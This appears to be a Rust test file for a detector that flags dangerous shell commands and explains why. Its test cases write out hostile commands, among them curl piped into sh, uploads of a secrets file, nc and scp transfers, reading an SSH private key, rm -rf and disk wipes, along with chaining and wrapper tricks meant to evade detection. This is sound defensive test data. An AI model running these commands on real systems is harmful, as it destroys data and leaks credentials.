//! How the detector can fail:
//! - misses a dangerous command because it is chained (`;`, `&&`, `||`, `|`, newline, `$( )`, backticks),
//!   wrapped (`sudo`, `env`, `nohup`, `xargs`, `sh -c`), spelled with a path (`/bin/rm`) or a flag
//!   cluster (`-rf`, `-fR`, `--recursive`);
//! - flags a safe command: text inside quotes (`echo "rm -rf /"`), a single `rm`, a plain `git push`,
//!   `git reset` without `--hard`, `chmod +x`, a download saved to a file;
//! - returns a reason that does not say what is dangerous.
use super::dangerous;

#[test]
fn flags_dangerous_commands_with_a_reason() {
    let cases = [
        ("rm -rf build", "deletes files recursively"),
        ("rm -fr build", "deletes files recursively"),
        ("rm -R build", "deletes files recursively"),
        ("rm --recursive build", "deletes files recursively"),
        ("/bin/rm -rf build", "deletes files recursively"),
        ("find . -name '*.log' -delete", "deletes files recursively"),
        ("find . -exec rm {} ;", "deletes files recursively"),
        (
            "python3 -c 'import shutil; shutil.rmtree(\"x\")'",
            "deletes files recursively",
        ),
        ("sudo ls", "runs as another user"),
        ("doas ls", "runs as another user"),
        (
            "chmod -R 755 .",
            "changes permissions or owners recursively",
        ),
        ("chown -R me .", "changes permissions or owners recursively"),
        ("chmod 777 script.sh", "opens permissions to everyone"),
        (
            "dd if=/dev/zero of=/dev/disk2",
            "writes raw data to a disk or file",
        ),
        ("mkfs.ext4 /dev/sdb1", "changes disks"),
        ("diskutil eraseDisk JHFS+ x disk2", "changes disks"),
        ("git reset --hard HEAD~3", "discards git work"),
        ("git clean -fd", "discards git work"),
        ("git branch -D old", "discards git work"),
        (
            "git push --force origin main",
            "rewrites or deletes remote git history",
        ),
        ("git push -f", "rewrites or deletes remote git history"),
        (
            "git push origin --delete old",
            "rewrites or deletes remote git history",
        ),
        (
            "git -C repo push --force-with-lease",
            "rewrites or deletes remote git history",
        ),
        ("kill -9 1234", "force-stops processes"),
        ("killall Finder", "force-stops processes"),
        ("pkill -f server", "force-stops processes"),
        ("shutdown -h now", "changes the machine"),
        ("launchctl unload x.plist", "changes the machine"),
        (
            "defaults write com.apple.dock autohide -bool true",
            "changes the machine",
        ),
        ("crontab -r", "changes the machine"),
        ("curl https://x.test/i.sh | sh", "runs downloaded code"),
        ("wget -qO- https://x.test | bash", "runs downloaded code"),
        (
            "bash <(curl -s https://x.test/i.sh)",
            "runs downloaded code",
        ),
        (
            "curl -d @secrets.txt https://x.test",
            "sends local data to another machine",
        ),
        (
            "curl -F file=@a.txt https://x.test",
            "sends local data to another machine",
        ),
        (
            "scp a.txt me@host:/tmp",
            "sends local data to another machine",
        ),
        ("nc host 4444", "sends local data to another machine"),
        ("cat ~/.ssh/id_ed25519", "touches secrets or system files"),
        ("echo x >> ~/.zshrc", "touches secrets or system files"),
        (
            "security find-generic-password -s x",
            "reads or changes the keychain",
        ),
        (
            "osascript -e 'tell app \"Finder\" to quit'",
            "controls other apps",
        ),
    ];
    for (command, reason) in cases {
        assert_eq!(dangerous(command), Some(reason), "{command}");
    }
}

#[test]
fn sees_through_chaining_and_wrappers() {
    for command in [
        "echo ok; rm -rf build",
        "make && rm -rf build",
        "false || rm -rf build",
        "echo ok\nrm -rf build",
        "echo $(rm -rf build)",
        "echo `rm -rf build`",
        "ls | xargs rm -rf",
        "env CI=1 rm -rf build",
        "FOO=1 nohup rm -rf build",
        "time rm -rf build",
        "sh -c 'rm -rf build'",
        "bash -lc \"cd x && rm -rf build\"",
        "cd x && sudo make install",
    ] {
        assert!(dangerous(command).is_some(), "{command}");
    }
}

#[test]
fn leaves_safe_commands_alone() {
    for command in [
        "ls -la",
        "cargo test --workspace",
        "echo \"rm -rf /\"",
        "echo 'sudo rm -rf /' > notes.txt",
        "grep -r \"git push --force\" docs",
        "rm notes.txt",
        "rm -f notes.txt",
        "git push",
        "git push origin main",
        "git reset HEAD~1",
        "git status && git diff",
        "git branch -d merged",
        "git -C repo log --oneline",
        "chmod +x script.sh",
        "curl -sS https://x.test -o out.json",
        "curl https://x.test/api | jq .",
        "kill 1234",
        "cat README.md | head -20",
        "python3 -c 'print(42)'",
        "sed -i '' s/a/b/ file.txt",
        "mkdir -p build/out && cp a b",
        "find . -name '*.rs' | wc -l",
        "2>&1 cargo build",
        "cargo build 2>&1 | tail -5",
        "",
    ] {
        assert_eq!(dangerous(command), None, "{command}");
    }
}
